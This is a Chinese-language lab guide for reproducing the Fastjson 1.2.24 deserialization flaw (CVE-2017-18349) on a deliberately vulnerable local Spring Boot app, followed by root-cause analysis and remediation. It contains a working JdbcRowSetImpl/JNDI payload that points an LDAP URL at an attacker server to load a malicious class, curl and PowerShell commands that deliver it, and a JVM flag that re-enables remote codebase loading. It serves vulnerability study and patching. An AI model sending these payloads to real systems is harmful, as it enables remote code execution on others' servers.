# Fastjson 1.2.24 反序列化漏洞复现指南

## 目录

1. [环境概述](#1-环境概述)
2. [漏洞原理](#2-漏洞原理)
3. [环境架构](#3-环境架构)
4. [前置条件](#4-前置条件)
5. [环境搭建](#5-环境搭建)
6. [验证正常业务功能](#6-验证正常业务功能)
7. [漏洞复现](#7-漏洞复现)
8. [漏洞原理深入分析](#8-漏洞原理深入分析)
9. [修复方案](#9-修复方案)
10. [参考资料](#10-参考资料)

---

## 1. 环境概述

本环境模拟了一个**真实的企业用户管理系统**，该系统使用以下技术栈：

| 组件 | 版本 | 说明 |
|------|------|------|
| Spring Boot | 2.7.18 | Web 应用框架 |
| Fastjson | **1.2.24** | 存在反序列化漏洞的 JSON 解析库 |
| JDK | 1.8 | Java 运行环境 |
| Maven | 3.x | 项目构建工具 |

**业务场景**：该系统对外提供 REST API，支持用户 CRUD 操作，同时提供一个"数据导入"接口 `/api/data/import` 用于接收外部系统的通用 JSON 数据。该数据导入接口使用了 `JSON.parse()` 方法，且 Fastjson 1.2.24 默认开启 autoType 功能，导致攻击者可以通过 `@type` 字段指定任意类进行反序列化，最终实现远程代码执行（RCE）。

---

## 2. 漏洞原理

### 2.1 核心问题

Fastjson 1.2.24 默认开启 `autoType` 功能，当调用 `JSON.parse(jsonString)` 或 `JSON.parseObject(jsonString)` 时，如果 JSON 字符串中包含 `@type` 字段，Fastjson 会根据 `@type` 的值来实例化对应的 Java 类。

### 2.2 攻击链

```
攻击者构造恶意 JSON
    │
    ▼
{"@type":"com.sun.rowset.JdbcRowSetImpl",
 "dataSourceName":"ldap://evil-ip:1389/EvilClass",
 "autoCommit":true}
    │
    ▼
Fastjson JSON.parse() 解析
    │
    ├─→ 根据 @type 实例化 com.sun.rowset.JdbcRowSetImpl
    ├─→ 调用 setDataSourceName("ldap://...")  设置 JNDI 地址
    └─→ 调用 setAutoCommit(true) 触发 connect()
            │
            ▼
        JdbcRowSetImpl.connect()
            │
            ▼
        InitialContext.lookup("ldap://evil-ip:1389/EvilClass")
            │
            ▼
        连接 LDAP 服务器，获取 JNDI Reference
            │
            ▼
        Reference 指向 HTTP 服务器上的恶意 .class 文件
            │
            ▼
        Java 类加载器下载并加载 EvilClass
            │
            ▼
        EvilClass 的 static{} 代码块执行 → RCE!
```

### 2.3 为什么选择 JdbcRowSetImpl

- `com.sun.rowset.JdbcRowSetImpl` 是 JDK 自带的类，几乎所有 JDK 环境都存在
- 它的 `connect()` 方法会执行 JNDI lookup
- `autoCommit` 属性的 setter 会触发 `connect()` 调用
- 不需要依赖任何第三方库

---

## 3. 环境架构

```
┌──────────────────────────────────────────────────┐
│             攻击者机器 (你的电脑)                    │
│                                                    │
│  ┌─────────────────────┐  ┌────────────────────┐  │
│  │  靶标应用 (8080)     │  │  利用服务器          │  │
│  │                     │  │                    │  │
│  │  Spring Boot App    │  │  LDAP :1389        │  │
│  │  + Fastjson 1.2.24  │  │  HTTP :8000        │  │
│  │                     │  │                    │  │
│  │  POST /api/users    │  │  托管 EvilClass    │  │
│  │  GET  /api/users    │  │                    │  │
│  │  POST /api/data/    │  │                    │  │
│  │       import ◄──────┼──┤  JNDI 回调          │  │
│  └─────────────────────┘  └────────────────────┘  │
│                                                    │
│  攻击流程：                                         │
│  1. 启动利用服务器 (LDAP + HTTP)                    │
│  2. 向靶标 /api/data/import 发送恶意 JSON           │
│  3. Fastjson 解析 → JNDI lookup → 加载 EvilClass   │
│  4. 恶意代码执行 (弹出计算器 / 创建文件)             │
└──────────────────────────────────────────────────┘
```

---

## 4. 前置条件

### 4.1 软件要求

| 软件 | 版本要求 | 验证命令 |
|------|----------|----------|
| JDK | **强烈建议 8u181 或更低** | `java -version` |
| Maven | 3.6+ | `mvn -version` |
| curl 或 Postman | 任意版本 | `curl --version` |

### 4.2 JDK 版本说明（非常重要！）

> ⚠️ **JDK 8u191+ (包括 8u191, 8u201, 8u202, ..., 8u45x 所有系列) 默认禁止了远程 JNDI 代码库加载。**
>
> 这是因为 Oracle 在 8u191/8u191 版本中修复了 `com.sun.jndi.ldap.object.trustURLCodebase` 默认为 `false`。

**你有两个选择：**

**选择 A（推荐 — 最方便）**：使用 JDK 8u181 或更早版本
- 从 [Oracle JDK Archive](https://www.oracle.com/java/technologies/javase/javase8-archive-downloads.html) 下载
- 或使用 [AdoptOpenJDK](https://adoptium.net/) 的早期版本

**选择 B**：在当前 JDK 上添加启动参数（适用于所有 JDK 版本）
- 在启动靶标应用时添加：`-Dcom.sun.jndi.ldap.object.trustURLCodebase=true`

```bash
java -Dcom.sun.jndi.ldap.object.trustURLCodebase=true -jar target/Fastjson-1.0-SNAPSHOT.jar
```

> 📝 **如何确认你的 JDK 版本？**
> ```bash
> java -version
> ```
> 输出示例：
> - `java version "1.8.0_181"` → ✅ 可以直接使用（无需额外参数）
> - `java version "1.8.0_202"` → ⚠️ 需要加 JVM 参数
> - `java version "1.8.0_451"` → ⚠️ 需要加 JVM 参数

---

## 5. 环境搭建

### 步骤 1：确认项目结构

确保你的项目目录结构如下：

```
Fastjson/
├── pom.xml                              # 主项目 Maven 配置
├── src/
│   └── main/
│       ├── java/org/example/
│       │   ├── Application.java         # Spring Boot 入口
│       │   ├── config/
│       │   │   └── FastjsonConfig.java  # Fastjson HTTP 转换器配置
│       │   ├── controller/
│       │   │   └── UserController.java  # REST 控制器（含漏洞端点）
│       │   ├── model/
│       │   │   ├── User.java            # 用户实体
│       │   │   └── ApiResponse.java     # API 响应包装
│       │   └── service/
│       │       └── UserService.java     # 用户业务服务
│       └── resources/
│           └── application.yml          # Spring Boot 配置
├── exploit/
│   ├── pom.xml                          # 利用工具 Maven 配置
│   └── src/main/java/exploit/
│       ├── ExploitServer.java           # LDAP + HTTP 利用服务器
│       └── EvilClass.java               # 恶意载荷类
└── VULN_REPRODUCE_STEPS.md             # 本文件
```

### 步骤 2：设置 JAVA_HOME 并编译

> ⚠️ **重要**：编译前必须将 `JAVA_HOME` 设置为 JDK 路径（不能是 JRE）。本项目需要设置 `JAVA_HOME`。

打开终端（Git Bash 推荐），设置 JDK 环境：

```bash
# 查找你的 JDK 安装路径（调整为你实际的 JDK 路径）
export JAVA_HOME="C:/Users/ljx/.jdks/openjdk-25.0.1"

# 验证
"$JAVA_HOME/bin/javac" -version
```

> 💡 如果你不确定 JDK 路径，执行 `cmd.exe //c "where javac"` 查找 javac.exe 的位置，取其父目录的父目录作为 JAVA_HOME。

### 步骤 3：编译靶标应用（漏洞应用）

进入项目根目录：

```bash
cd D:\environment\products\java\Fastjson\Fastjson
```

编译并打包靶标应用：

```bash
mvn clean package -DskipTests
```

预期输出：
```
[INFO] BUILD SUCCESS
[INFO] ------------------------------------------------------------------------
```

### 步骤 4：编译利用工具

进入 exploit 目录：

```bash
cd exploit
```

编译利用服务器（已设置 JAVA_HOME 的情况下）：

```bash
mvn clean package -DskipTests
```

预期输出：
```
[INFO] BUILD SUCCESS
```

编译完成后会生成 `target/fastjson-exploit-1.0-SNAPSHOT.jar`（包含 UnboundID 依赖的 fat jar），其中已内置 EvilClass.class 字节码。

返回到项目根目录：

```bash
cd ..
```

---

## 6. 验证正常业务功能

在复现漏洞前，先验证系统正常功能是否正常工作。

### 步骤 5：启动靶标应用

首先，确认你的 JDK 版本，然后选择合适的启动方式。

> 📝 **你的运行环境**：`java -version` 显示 `1.8.0_202`，属于 JDK 8u191+，必须使用**方式 B**。

**方式 A：JDK 版本 ≤ 8u181（无需额外参数）**

```bash
java -jar target/Fastjson-1.0-SNAPSHOT.jar
```

**方式 B：JDK 版本 ≥ 8u191（需要添加 JVM 参数）← 你需要用这个**

```bash
java -Dcom.sun.jndi.ldap.object.trustURLCodebase=true -jar target/Fastjson-1.0-SNAPSHOT.jar
```

启动成功后，你应该看到类似以下日志：

```
  .   ____          _            __ _ _
 /\\ / ___'_ __ _ _(_)_ __  __ _ \ \ \ \
( ( )\___ | '_ | '_| | '_ \/ _` | \ \ \ \
 \\/  ___)| |_)| | | | | || (_| |  ) ) ) )
  '  |____| .__|_| |_|_| |_\__, | / / / /
 =========|_|==============|___/=/_/_/_/
 :: Spring Boot ::               (v2.7.18)

... INFO ... Application : Starting Application ...
... INFO ... TomcatWebServer : Tomcat started on port(s): 8080 (http)
... INFO ... Application : Started Application in X.XXX seconds
```

> ⚠️ **如果端口 8080 被占用**，在 `application.yml` 中修改 `server.port` 为其他端口（如 8088）。

### 步骤 6：测试正常业务接口

打开**新的终端**窗口，执行以下测试：

#### 6.1 创建用户（正常功能）

```bash
curl -X POST http://localhost:8080/api/users ^
  -H "Content-Type: application/json" ^
  -d "{\"username\":\"testuser\",\"email\":\"test@company.com\",\"role\":\"USER\",\"department\":\"QA\"}"
```

> 💡 **Windows CMD 注意**：使用 `^` 换行，使用 `\"` 转义引号。
>
> 💡 **PowerShell**：使用 ` 换行，JSON 中用 `\`"` 转义引号。
>
> 💡 **Git Bash**：使用 `\` 换行，JSON 中用 `\"` 转义引号。

**预期响应**（正常）：
```json
{
    "code": 200,
    "message": "User created successfully",
    "data": {
        "id": 4,
        "username": "testuser",
        "email": "test@company.com",
        "role": "USER",
        "department": "QA"
    }
}
```

#### 6.2 查看所有用户

```bash
curl http://localhost:8080/api/users
```

**预期响应**：
```json
{
    "code": 200,
    "message": "success",
    "data": [
        {"id": 1, "username": "admin", ...},
        {"id": 2, "username": "zhangsan", ...},
        {"id": 3, "username": "lisi", ...},
        {"id": 4, "username": "testuser", ...}
    ]
}
```

#### 6.3 正常数据导入（业务正常流程）

```bash
curl -X POST http://localhost:8080/api/data/import ^
  -H "Content-Type: application/json" ^
  -d "{\"source\":\"ERP\",\"records\":[{\"name\":\"widget\",\"qty\":100}],\"timestamp\":\"2024-01-15T10:30:00\"}"
```

**预期响应**（正常）：
```json
{
    "code": 200,
    "message": "Data imported successfully",
    "data": {
        "source": "ERP",
        "records": [{"name": "widget", "qty": 100}],
        "timestamp": "2024-01-15T10:30:00"
    }
}
```

---

## 7. 漏洞复现

### 步骤 6：启动利用服务器

打开**第三个终端**窗口，设置 JAVA_HOME 并进入 exploit 目录：

```bash
export JAVA_HOME="C:/Users/ljx/.jdks/openjdk-25.0.1"
cd D:\environment\products\java\Fastjson\Fastjson\exploit
```

> 利用服务器已经将 EvilClass.class 内嵌在 jar 中，从 classpath 自动加载，无需额外配置。

**启动利用服务器（方式 A — 推荐：直接用 shade jar）：**

```bash
java -cp target/fastjson-exploit-1.0-SNAPSHOT.jar exploit.ExploitServer
```

**或者指定自定义端口（方式 B）：**

```bash
# 参数: LDAP端口 HTTP端口
java -cp target/fastjson-exploit-1.0-SNAPSHOT.jar exploit.ExploitServer 1389 8000
```

预期输出：
```
[+] Loaded EvilClass bytecode: XXXX bytes
[+] HTTP server started on 0.0.0.0:8000
[+] LDAP server started on 0.0.0.0:1389

[*] Exploit server ready. Waiting for connections...
[*] Target JSON payload:
    {
        "@type": "com.sun.rowset.JdbcRowSetImpl",
        "dataSourceName": "ldap://127.0.0.1:1389/EvilClass",
        "autoCommit": true
    }
```

> ⚠️ **注意**：保持此终端窗口运行，不要关闭。

### 步骤 8：发送恶意 JSON 载荷（触发漏洞）

回到**第二个终端**（测试终端），发送恶意 JSON payload：

```bash
curl -X POST http://localhost:8080/api/data/import ^
  -H "Content-Type: application/json" ^
  -d "{\"@type\":\"com.sun.rowset.JdbcRowSetImpl\",\"dataSourceName\":\"ldap://127.0.0.1:1389/EvilClass\",\"autoCommit\":true}"
```

> ⚠️ **重要**：如果之前修改了靶标端口（不是 8080），请相应修改 URL。

### 步骤 9：观察结果

#### 9.1 利用服务器终端

你应该看到：

```
[LDAP] Received lookup request, msgId=1
[LDAP] Sent JNDI Reference -> http://127.0.0.1:8000
[HTTP] Served EvilClass.class (XXXX bytes) to /127.0.0.1:XXXXX
```

#### 9.2 靶标应用终端

你应该看到类似以下输出：

```
╔══════════════════════════════════════════════════╗
║  [!] FASTJSON RCE PROOF OF CONCEPT              ║
║  EvilClass.static{} executed successfully!      ║
╚══════════════════════════════════════════════════╝

[*] Operating System: Windows 10
[*] Java Version: 1.8.0_181
[*] Working Directory: D:\environment\products\java\Fastjson\Fastjson
[*] Current User: ljx
[+] Proof file created: C:\Users\ljx\AppData\Local\Temp\fastjson_rce_proof.txt
[+] RCE CONFIRMED — arbitrary code executed on target.
```

#### 9.3 计算器弹窗

如果在 Windows 上运行，**计算器（calc.exe）会自动弹出**，这是 RCE 的视觉确认。

#### 9.4 验证 RCE 证明文件

```bash
type %TEMP%\fastjson_rce_proof.txt
```

```bash
type C:\Users\%USERNAME%\AppData\Local\Temp\fastjson_rce_proof.txt
```

---

## 8. 漏洞原理深入分析

### 8.1 代码层面的漏洞

在 `UserController.java` 中，存在漏洞的代码是：

```java
// 第 54 行 — 漏洞点
@PostMapping("/api/data/import")
public ApiResponse<?> importData(@RequestBody String jsonData) {
    Object data = JSON.parse(jsonData);  // ← 危险！未指定目标类型
    ...
}
```

对比安全的代码：

```java
// 第 24 行 — 安全（指定了目标类型 User.class）
@PostMapping("/api/users")
public ApiResponse<User> createUser(@RequestBody String jsonData) {
    User user = JSON.parseObject(jsonData, User.class);  // ← 安全！锁定了类型
    ...
}
```

### 8.2 Fastjson 解析流程

```
JSON.parse(jsonString)
    │
    ├─ 词法分析（Lexer）
    │    将 JSON 字符串转换为 token 流
    │
    ├─ 遇到 "@type" 键
    │    ├─ 调用 ParserConfig.getDeserializer()
    │    ├─ 加载指定的类
    │    └─ 获取该类的 JavaBeanDeserializer
    │
    ├─ 反序列化（JavaBeanDeserializer.deserialze()）
    │    ├─ 反射创建实例：JdbcRowSetImpl.class.newInstance()
    │    ├─ 解析每个字段 → 调用对应的 setter
    │    │    ├─ setDataSourceName("ldap://127.0.0.1:1389/EvilClass")
    │    │    └─ setAutoCommit(true)
    │    │          │
    │    │          └─→ JdbcRowSetImpl.connect()
    │    │                │
    │    │                └─→ InitialContext.lookup("ldap://...")
    │    │                      │
    │    │                      └─→ JNDI 查询 LDAP 服务器
    │    │                            │
    │    │                            └─→ 下载并加载 EvilClass
    │    │                                  │
    │    │                                  └─→ static{} 执行 → RCE!
    │    └─ 返回对象
    │
    └─ 返回解析结果
```

### 8.3 LDAP JNDI Reference 注入

利用服务器返回的 LDAP 条目包含以下 JNDI Reference 属性：

| 属性 | 值 | 作用 |
|------|-----|------|
| `objectClass` | `javaNamingReference` | 标识这是一个 JNDI 引用条目 |
| `javaClassName` | `EvilClass` | 要加载的类名 |
| `javaCodeBase` | `http://127.0.0.1:8000/` | 类文件的 HTTP 下载地址 |
| `javaFactory` | `EvilClass` | 工厂类名（与 javaClassName 相同） |

当 JNDI 客户端（目标应用）收到这个 LDAP 条目后：
1. 识别 `objectClass=javaNamingReference`
2. 构造 `javax.naming.Reference` 对象
3. 调用 `Reference.getFactoryClassLocation()` 获取 URL
4. 从 HTTP 服务器下载 `.class` 文件
5. 调用 `Class.forName()` → `ClassLoader.loadClass()` 加载类
6. 类的 `static{}` 代码块自动执行 → RCE

---

## 9. 修复方案

### 9.1 立即修复（对于 Fastjson 1.2.24 用户）

#### 方案 1：升级 Fastjson 版本

```xml
<dependency>
    <groupId>com.alibaba</groupId>
    <artifactId>fastjson</artifactId>
    <version>1.2.83</version>  <!-- 或更高版本 -->
</dependency>
```

并在代码中关闭 autoType：

```java
ParserConfig.getGlobalInstance().setAutoTypeSupport(false);
```

#### 方案 2：使用 `SafeMode`

Fastjson 1.2.68+ 引入了 SafeMode，完全禁用 autoType：

```java
ParserConfig.getGlobalInstance().setSafeMode(true);
```

#### 方案 3：替换为 Jackson（推荐）

```xml
<dependency>
    <groupId>com.fasterxml.jackson.core</groupId>
    <artifactId>jackson-databind</artifactId>
</dependency>
```

### 9.2 代码层面修复（不替换库的情况）

**错误做法**（漏洞版本）：

```java
Object data = JSON.parse(jsonData);  // 危险！允许任意 @type
```

**正确做法**：

```java
// 方案 A：指定目标类型（如果是已知类型）
User user = JSON.parseObject(jsonData, User.class);

// 方案 B：使用 JSONObject（不需要 @type 功能时）
JSONObject data = JSON.parseObject(jsonData);

// 方案 C：配置 ParserConfig
static {
    ParserConfig.getGlobalInstance().setAutoTypeSupport(false);
}
```

### 9.3 纵深防御

1. **网络层面**：限制出站连接，防火墙阻止不必要的 LDAP/RMI 外连
2. **JVM 层面**：使用高版本 JDK（8u191+），`trustURLCodebase` 默认关闭
3. **监控层面**：监控 JNDI 外部连接请求
4. **WAF 层面**：检测 JSON 中的 `@type` 字段和 JNDI URL 模式

---

## 10. 参考资料

- [Fastjson 官方漏洞公告](https://github.com/alibaba/fastjson/wiki/security_update)
- [marshalsec — JNDI 利用工具](https://github.com/mbechler/marshalsec)
- [CVE-2017-18349 — Fastjson 1.2.24 反序列化漏洞](https://nvd.nist.gov/vuln/detail/CVE-2017-18349)
- [OWASP — Deserialization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html)
- [JNDI 注入原理](https://www.blackhat.com/docs/us-16/materials/us-16-Munoz-A-Journey-From-JNDI-LDAP-Manipulation-To-RCE.pdf)

---

## 附录 A：PowerShell 版本的 curl 命令

如果你使用 PowerShell，双引号转义方式不同：

```powershell
# 正常创建用户
curl -X POST http://localhost:8080/api/users `
  -H "Content-Type: application/json" `
  -d '{\"username\":\"testuser\",\"email\":\"test@company.com\",\"role\":\"USER\",\"department\":\"QA\"}'

# 发送恶意载荷（漏洞复现）
curl -X POST http://localhost:8080/api/data/import `
  -H "Content-Type: application/json" `
  -d '{\"@type\":\"com.sun.rowset.JdbcRowSetImpl\",\"dataSourceName\":\"ldap://127.0.0.1:1389/EvilClass\",\"autoCommit\":true}'
```

或者使用 PowerShell 的 `Invoke-WebRequest`：

```powershell
$body = @"
{
    "@type": "com.sun.rowset.JdbcRowSetImpl",
    "dataSourceName": "ldap://127.0.0.1:1389/EvilClass",
    "autoCommit": true
}
"@
Invoke-WebRequest -Uri http://localhost:8080/api/data/import -Method POST -ContentType "application/json" -Body $body
```

## 附录 B：故障排除

| 问题 | 可能原因 | 解决方案 |
|------|----------|----------|
| `BUILD FAILURE` | Maven 或 JDK 未正确安装 | 确认 `java -version` 和 `mvn -version` 正常 |
| 端口 8080 被占用 | 其他应用占用了 8080 | 修改 `application.yml` 中的端口 |
| LDAP 连接被拒绝 | 利用服务器未启动 | 确认第三个终端中利用服务器正在运行 |
| 利用服务器没反应 | JDK ≥ 8u191 限制了远程 JNDI | 在靶标应用启动时加 `-Dcom.sun.jndi.ldap.object.trustURLCodebase=true` |
| 计算器没弹出 | 非 Windows 系统 | 正常现象，检查 `/tmp/fastjson_rce_proof.txt` |
| `ClassNotFoundException` | JDK 版本问题或类路径问题 | 确认 JDK 版本；某些 JDK 中 `JdbcRowSetImpl` 可能在不同包中 |
| curl 命令报错 | Windows CMD 转义问题 | 使用 Git Bash 或 PowerShell，或使用 Postman 等 GUI 工具 |
